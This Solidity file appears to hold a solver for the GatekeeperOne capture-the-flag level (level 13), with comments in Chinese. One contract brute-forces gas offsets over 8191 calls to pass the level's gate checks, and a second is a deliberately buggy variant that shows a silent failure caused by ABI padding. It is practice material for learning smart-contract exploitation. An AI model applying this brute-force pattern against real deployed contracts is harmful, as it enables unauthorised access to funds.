// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

// 用户在 Sepolia 上实际通关的帮手（第 13 关），只改了一点：
// 钥匙由调用者传入——本地测试里 tx.origin 是测试合约地址、不是用户钱包，
// 钥匙须从测试的 tx.origin 现算；链上打法里钥匙是写死的 0x123456780000878f。
contract GatekeeperOneAttack {
    function enter(address target, bytes8 key) public {
        bool ok = false;
        for (uint256 i = 0; !ok && i < 8191; i++) {
            (ok,) = target.call{gas: 100000 + i}(abi.encodeWithSignature("enter(bytes8)", key));
        }
    }
}

// 对照组：同一把钥匙、同一个值，但以 uint64（数字）类型传进打包函数。
// 数字靠右编码，bytes8 要求靠左——每次尝试都在目标的分发器里因补位校验
// 只烧 196 gas 就 revert，8191 次全灭且不报错（静默失败）。
contract GatekeeperOneAttackBuggy {
    function enter(address target, uint64 keyAsNumber) public {
        bool ok = false;
        for (uint256 i = 0; !ok && i < 8191; i++) {
            (ok,) = target.call{gas: 100000 + i}(abi.encodeWithSignature("enter(bytes8)", keyAsNumber));
        }
    }
}
